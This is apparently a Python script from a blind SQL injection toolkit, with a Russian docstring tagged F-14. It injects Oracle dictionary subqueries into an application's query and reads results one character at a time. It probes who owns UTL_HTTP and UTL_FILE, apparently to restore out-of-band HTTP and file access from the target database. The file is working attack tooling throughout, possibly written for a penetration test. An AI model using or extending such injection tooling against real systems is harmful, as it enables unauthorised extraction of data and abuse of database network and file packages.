"""Владелец видимого UTL_HTTP и UTL_FILE — побайтное чтение (F-14).

Неквалифицированные имена столбцов словаря в этом контексте разрешаются не
в словарь, а в область видимости внешнего запроса приложения — на этом
сломалось прежнее чтение `OWNER`. Поэтому все обращения к словарю здесь
квалифицированы алиасом (`P.OWNER`, `A.OWNER`, `G.PROCEDURE_NAME`), а само
значение читается посимвольно существующим механизмом `read_task`.

Что выясняется:

  * `ALL_TAB_PRIVS` — владелец объекта, на который выдана привилегия
    `PUBLIC`/`EXECUTE` (единственная строка по `TABLE_NAME='UTL_HTTP'`);
  * `ALL_OBJECTS` — владелец объекта с таким именем (`SYS.UTL_HTTP` и,
    возможно, одноимённый объект в схеме приложения).

Если владелец привилегии — не SYS, значит в базе есть пакет с именем
`UTL_HTTP` в схеме приложения: он перекрывает `SYS.UTL_HTTP` при
разрешении имён, и вызов `UTL_HTTP.REQUEST(...)` падает на разборе.

Запуск: python3 tools/grp/exec_owner.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402

TASKS = [
    ('owner_utl_http_priv',
     "(SELECT MIN(P.OWNER) FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP')",
     32),
    ('owner_utl_http_obj',
     "(SELECT MIN(A.OWNER) FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP')",
     32),
    ('owner_utl_file_priv',
     "(SELECT MIN(P.OWNER) FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_FILE')",
     32),
    ('subproc_utl_http',
     "(SELECT MIN(G.PROCEDURE_NAME) FROM ALL_ARGUMENTS G"
     " WHERE G.PACKAGE_NAME='UTL_HTTP')",
     24),
]


def main():
    pp.patch_timeout()
    wanted = sys.argv[1:] or None
    for key, expr, maxlen in TASKS:
        if wanted and key not in wanted:
            continue
        try:
            text = pp.read_task(key, expr, maxlen)
            print('%s → %r' % (key, text), flush=True)
        except Exception as exc:  # noqa: BLE001
            print('%s: сбой %s' % (key, str(exc)[:100]), flush=True)


if __name__ == '__main__':
    main()
